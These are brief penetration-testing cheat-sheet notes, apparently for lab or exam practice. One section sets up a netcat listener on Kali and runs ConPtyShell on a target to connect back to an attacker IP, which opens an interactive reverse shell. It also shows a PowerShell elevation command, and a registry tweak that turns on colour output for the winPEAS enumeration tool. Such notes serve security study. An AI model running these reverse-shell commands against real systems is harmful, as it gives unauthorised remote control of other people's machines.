##### interactive shell
```
on kali: stty raw -echo; (stty size; cat) | nc -lvnp 3001

on target:

./ConPtyShell.exe 192.168.45.203 8823

Start-Process powershell -Verb runAs
```

##### winpeas with out color 

`REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1 `
